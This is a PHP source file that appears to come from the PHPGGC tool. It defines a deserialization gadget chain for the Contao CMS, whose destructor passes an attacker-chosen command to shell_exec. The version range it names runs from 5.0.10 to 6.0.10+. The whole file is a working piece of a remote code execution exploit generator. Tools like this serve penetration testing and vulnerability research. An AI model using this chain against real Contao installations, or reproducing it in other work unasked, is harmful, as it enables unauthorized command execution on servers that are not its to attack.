<?php

namespace GadgetChain\Contao;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '5.0.10 <= 6.0.10+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'contao/core-bundle with symfony/console >= 6.4.27, >= 7.3.5 or >= 8.0.0.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Contao\Database\Result($parameters['command']);
    }
}
